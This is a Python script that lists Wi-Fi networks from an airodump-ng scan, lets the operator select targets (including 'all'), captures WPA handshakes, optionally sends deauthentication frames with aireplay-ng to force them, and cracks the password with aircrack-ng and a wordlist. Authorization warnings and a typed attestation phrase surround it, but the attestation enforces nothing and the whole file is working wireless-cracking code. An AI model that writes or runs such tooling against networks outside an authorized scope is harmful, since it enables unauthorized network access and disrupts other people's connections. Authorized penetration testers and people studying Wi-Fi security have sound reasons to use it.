#!/usr/bin/env python3
"""Interactive Wi-Fi audit target picker + runner for AUTHORIZED engagements.

Workflow:
  1. You scan with airodump-ng and write a CSV:
       sudo airodump-ng -w scan --output-format csv wlp5s0mon
     (Ctrl-C after it has seen the APs. It writes scan-01.csv.)
  2. This tool lists the discovered networks and lets you SELECT which to audit.
  3. For each selected network it captures a handshake and runs aircrack-ng
     against your wordlist (e.g. the phone_wordlist.txt generator output).

You are the authorized tester. Selecting targets is your attestation that each
one is within your written engagement scope. The tool logs your selection with a
timestamp as an audit trail. It will NOT auto-select or auto-target anything.

Only run against networks you own or are explicitly authorized in writing to test.
"""
from __future__ import annotations

import argparse
import csv
import datetime as dt
import getpass
import subprocess
import sys
from dataclasses import dataclass


@dataclass
class AP:
    bssid: str
    channel: str
    power: str
    privacy: str
    essid: str


def parse_airodump_csv(path: str) -> list[AP]:
    """Read the AP section of an airodump-ng CSV (stops at the client section)."""
    aps: list[AP] = []
    with open(path, newline="", encoding="utf-8", errors="replace") as fh:
        rows = list(csv.reader(fh))
    for row in rows:
        cells = [c.strip() for c in row]
        if not cells or not cells[0]:
            continue
        if cells[0] == "BSSID":            # AP header; real rows follow
            continue
        if cells[0] == "Station MAC":      # start of client section -> done
            break
        # BSSID, First seen, Last seen, channel, Speed, Privacy, Cipher, Auth,
        # Power, #beacons, #IV, LAN IP, ID-length, ESSID, Key
        if len(cells) >= 14 and ":" in cells[0]:
            aps.append(AP(
                bssid=cells[0],
                channel=cells[3],
                privacy=cells[5],
                power=cells[8],
                essid=cells[13] or "<hidden>",
            ))
    return aps


def show(aps: list[AP]) -> None:
    print(f"\n{'#':>3}  {'BSSID':<18} {'CH':>3} {'PWR':>4}  {'ENC':<10} ESSID")
    print("-" * 70)
    for i, ap in enumerate(aps, 1):
        print(f"{i:>3}  {ap.bssid:<18} {ap.channel:>3} {ap.power:>4}  "
              f"{ap.privacy:<10} {ap.essid}")
    print()


def parse_selection(text: str, n: int) -> list[int]:
    """Turn '1,3,5-7' or 'all' into a list of 1-based indices."""
    text = text.strip().lower()
    if text in ("all", "*"):
        return list(range(1, n + 1))
    picked: set[int] = set()
    for part in text.replace(" ", "").split(","):
        if not part:
            continue
        if "-" in part:
            a, b = part.split("-", 1)
            picked.update(range(int(a), int(b) + 1))
        else:
            picked.add(int(part))
    return sorted(i for i in picked if 1 <= i <= n)


def attest(selected: list[AP], logpath: str) -> bool:
    """Require an explicit in-scope attestation and log it. Returns True to proceed."""
    print("You selected the following target(s):")
    for ap in selected:
        print(f"   - {ap.essid}  ({ap.bssid})")
    print()
    if len(selected) > 1:
        print(f"That is {len(selected)} networks. Each one must be inside your")
        print("written, authorized engagement scope. Networks that merely appear")
        print("in your scan (tenants, neighbors, personal hotspots) are NOT in scope")
        print("just because they are detectable.")
    reply = input('Type "I am authorized" to confirm and log this selection: ').strip()
    if reply != "I am authorized":
        print("Not confirmed. Nothing was targeted.")
        return False
    stamp = dt.datetime.now().isoformat(timespec="seconds")
    with open(logpath, "a", encoding="utf-8") as fh:
        fh.write(f"\n=== {stamp}  operator={getpass.getuser()} ===\n")
        for ap in selected:
            fh.write(f"  {ap.bssid}  ch{ap.channel}  {ap.essid}\n")
    print(f"Logged to {logpath}\n")
    return True


def capture_and_crack(ap: AP, iface: str, wordlist: str, secs: int,
                      deauth: int = 0) -> None:
    """Capture a handshake for one AP, optionally deauth to force it, then crack.

    `deauth` > 0 sends that many deauth frames (needs an injection-capable adapter,
    e.g. the RTL8821AU in monitor mode) to make a client reconnect so a handshake
    is captured. This is an active test of an in-scope network only.
    """
    tag = ap.bssid.replace(":", "")
    cap_prefix = f"handshake_{tag}"
    print(f"\n[*] {ap.essid} ({ap.bssid}) ch{ap.channel}: capturing ~{secs}s ...")
    try:
        proc = subprocess.Popen(
            ["airodump-ng", "-c", ap.channel, "--bssid", ap.bssid,
             "-w", cap_prefix, "--output-format", "pcap", iface],
        )
    except FileNotFoundError:
        sys.exit("airodump-ng not found. Install the aircrack-ng suite first.")
    try:
        if deauth > 0:
            import time
            time.sleep(5)  # let airodump lock onto the AP first
            print(f"[*] Sending {deauth} deauth frame(s) to force a reconnect ...")
            subprocess.run(["aireplay-ng", "--deauth", str(deauth),
                            "-a", ap.bssid, iface])
        proc.wait(timeout=secs)
    except subprocess.TimeoutExpired:
        proc.terminate()
    cap = f"{cap_prefix}-01.cap"
    print(f"[*] Running aircrack-ng on {cap} ...")
    subprocess.run(["aircrack-ng", "-w", wordlist, "-b", ap.bssid, cap])


def main() -> None:
    p = argparse.ArgumentParser(description=__doc__)
    p.add_argument("csv", help="airodump-ng CSV from your scan, e.g. scan-01.csv")
    p.add_argument("--iface", default="wlan0mon",
                   help="monitor interface for capture/injection (the RTL8821AU)")
    p.add_argument("--wordlist", required=True, help="wordlist file for aircrack-ng")
    p.add_argument("--seconds", type=int, default=60, help="capture window per AP")
    p.add_argument("--deauth", type=int, default=0,
                   help="deauth frames to force a handshake (0 = passive wait). "
                        "Needs an injection-capable adapter. Authorized targets only.")
    p.add_argument("--log", default="scope_attestation.log", help="audit-trail log")
    p.add_argument("--dry-run", action="store_true",
                   help="only select + log; do not capture or crack")
    args = p.parse_args()

    aps = parse_airodump_csv(args.csv)
    if not aps:
        sys.exit("No access points found in that CSV.")
    show(aps)

    raw = input("Select targets (e.g. 1,3,5-7 or 'all'), or 'q' to quit: ")
    if raw.strip().lower() in ("q", "quit", ""):
        sys.exit("Nothing selected.")
    idx = parse_selection(raw, len(aps))
    if not idx:
        sys.exit("Nothing selected.")
    selected = [aps[i - 1] for i in idx]

    if not attest(selected, args.log):
        return
    if args.dry_run:
        print("Dry run: selection logged, no capture performed.")
        return
    for ap in selected:
        capture_and_crack(ap, args.iface, args.wordlist, args.seconds, args.deauth)


if __name__ == "__main__":
    main()
